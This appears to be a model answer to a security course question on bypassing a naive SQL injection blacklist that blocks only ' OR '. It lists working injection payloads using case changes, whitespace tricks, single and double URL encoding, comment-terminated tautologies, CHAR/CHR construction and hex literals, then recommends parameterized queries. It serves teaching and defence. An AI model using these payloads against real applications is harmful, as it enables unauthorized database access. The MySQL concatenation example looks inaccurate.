# Question B.3 — Defeating a Naive Blacklist Defence

The server's defence — checking for the substring `' OR '` (with a single space on each side) — is a **fragile blacklist approach** that can be defeated in numerous ways.

## 1. Case-insensitive matching

If the check is case-sensitive, the attacker can simply vary the case:

```
' or '1' = '1
' Or '1' = '1
' oR '1' = '1
```

Most real-world blacklist checks are case-sensitive, making this the simplest bypass.

## 2. Different whitespace characters

The filter looks for a single ASCII space (0x20) on each side of `OR`. The attacker can substitute:

- **Tab characters:** `'	OR	'1' = '1` (using `\t`)
- **Multiple spaces:** `'  OR  '1' = '1`
- **Newline/CR:** `'
OR
'1' = '1`
- **Unicode whitespace:** Non-breaking space (`\u00A0`), en space (`\u2002`), em space (`\u2003`), zero-width space (`\u200B`), etc.

Many web frameworks also normalize whitespace in different ways before or after the check, which the attacker can exploit.

## 3. URL encoding

If the check is applied before URL decoding, the attacker can encode the problematic characters:

```
%27%20OR%20%271%27%20%3D%20%271
```

Where `%27` is `'`, `%20` is space, and `%3D` is `=`. If the server decodes the URL *after* checking for the substring, the blacklist is bypassed.

## 4. Alternative SQL syntax

The attacker does not need to use `OR '1' = '1` at all. Other equivalent tautologies include:

```
' OR 1 = 1--
' OR true--
' OR NOT 0 = 1--
' OR 1#
```

If the comment markers `--` or `#` are not filtered, these bypass the check entirely because the specific substring `' OR '` does not appear. For example:

```sql
SELECT * FROM users WHERE username = 'alice' AND password = '' OR 1=1--'
```

Here `OR 1=1` (without surrounding single quotes) achieves the same effect without triggering the `' OR '` filter.

## 5. String concatenation / function-based injection

In some databases, the attacker can use string functions to build the malicious payload dynamically, so the literal substring never appears:

- MySQL: `CHAR(39) . ' OR ' . CHAR(39) . '1' . CHAR(39) . ' = ' . CHAR(39) . '1' . CHAR(39)` — constructs the string from character codes.
- PostgreSQL: `CHR(39) || 'OR' || CHR(39)`

## 6. Double URL encoding

If the URL is decoded twice by the server (e.g., once by the proxy and once by the application), encoding the payload with double encoding defeats a single-pass check:

```
%2527%2520OR%2520%25271%2527%2520%253D%2520%25271
```

The first decode turns `%25` into `%`, yielding the still-encoded payload. The second decode produces the original malicious string.

## 7. Binary/hex representation

In databases that support it, the attacker can use hex encoding for parts of the query:

```sql
SELECT * FROM users WHERE password = 0x27204f5220313d312d2d  -- ' OR 1=1-- in hex
```

## Summary

The defence is **easily defeated** because:

1. **Case variation** — `' or '` vs `' OR '`
2. **Whitespace variation** — tabs, multiple spaces, Unicode spaces
3. **Encoding tricks** — URL encoding, double encoding, hex encoding
4. **Alternative syntax** — `OR 1=1`, `OR true`, `OR NOT 0=1` (with comment markers)
5. **String manipulation** — dynamic construction via `CHAR()`, `CONCAT()`, etc.

Blacklist-based filtering is inherently brittle. The only robust defence against SQL injection is **parameterized queries** (prepared statements), which ensure that user input is always treated as data — never as executable SQL code.
